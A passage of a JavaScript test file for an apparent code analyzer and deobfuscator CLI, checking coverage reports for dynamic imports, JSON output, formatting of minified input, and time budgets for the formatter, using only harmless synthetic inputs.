  const source = `import('./setup.js'); import(modulePath);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.equal(report.metadata.parsed, true);
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_dynamic_import'));
  assert.ok(report.coverage.reasons.includes('external_scripts_not_analyzed'));
  assert.equal(report.verdict.confidence, 'medium');
  assert.deepEqual(report.input.externalScripts, ['./setup.js']);
  assert.equal(report.input.unresolvedDynamicImports, true);
  const human = invoke(['analyze', '-'], source);
  assert.equal(human.status, 0, human.stderr);
  assert.match(human.stdout, /import\(\) destination could not be resolved/i);
});

test('CLI signals external coverage when an import specifier exceeds the report budget', () => {
  const source = `import("./${'x'.repeat(1024 * 1024)}.js");`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.externalScriptsTruncated, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('external_scripts_not_analyzed'));
});

test('deobfuscate formats minified source with nothing to decode', () => {
  const result = invoke(['deobfuscate', '-'], 'function f(a,b){if(a){return b}return a+b}');
  assert.equal(result.status, 0, result.stderr);
  assert.ok(result.stdout.includes('function f(a, b) {\n  if (a) {'), result.stdout);
});

test('deobfuscate --json carries formatted code', () => {
  const result = invoke(['deobfuscate', '-', '--json'], 'function f(a,b){if(a){return b}return a+b}');
  assert.equal(result.status, 0, result.stderr);
  assert.ok(JSON.parse(result.stdout).code.includes('function f(a, b) {'));
});

test('analyze --json carries formatted deobfuscated code, findings unchanged', () => {
  const input = 'eval(x);function f(a,b){return a}';
  const result = invoke(['analyze', '-', '--json'], input);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.ok(report.deobfuscated.code.includes('function f(a, b) {'));
  assert.deepEqual(report.findings[0].location, analyze(input).findings[0].location);
});

test('deobfuscate formats a large minified input in time', () => {
  // About 320 KB. It must finish formatting inside FORMAT_MS on a slow CI runner too: 44,000 functions
  // (1.4 MB) took 3.3 s to format locally and overran the 8 s budget on CI, which ran about 3 times slower.
  // Overrunning the budget is covered by the next test.
  const count = 10_000;
  const input = Array.from({ length: count }, (_, index) => `function f${index}(a,b){return a+b};`).join('');
  const result = invoke(['deobfuscate', '-'], input, 30_000); // analysis plus the formatting budget
  assert.equal(result.status, 0, result.stderr);
  assert.equal(result.stderr, '');
  assert.ok(result.stdout.split('\n').length > count);
});

test('formatting that overruns its budget is stopped and the run still succeeds', () => {
  // Deep nesting that the formatter is slow on but the analyzer reads quickly.
  const piece = `${'f(()=>'.repeat(50)}1${')'.repeat(50)};`;
  const input = piece.repeat(Math.ceil(200_000 / piece.length));
  const started = Date.now();
  const result = invoke(['analyze', '-', '--json'], input, 30_000); // the formatting budget plus analysis
  const elapsed = Date.now() - started;
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.ok(report.deobfuscated.code === input, 'the readable code is left unformatted');
  // Whichever ends the worker first, its deadline or its memory cap; the timer itself is tested in hosts.test.js.
  assert.match(result.stderr, /^formatting stopped \((timeout|error)\); some readable code is shown unformatted$/m);
  assert.ok(elapsed < 20_000, `took ${elapsed} ms`);
});
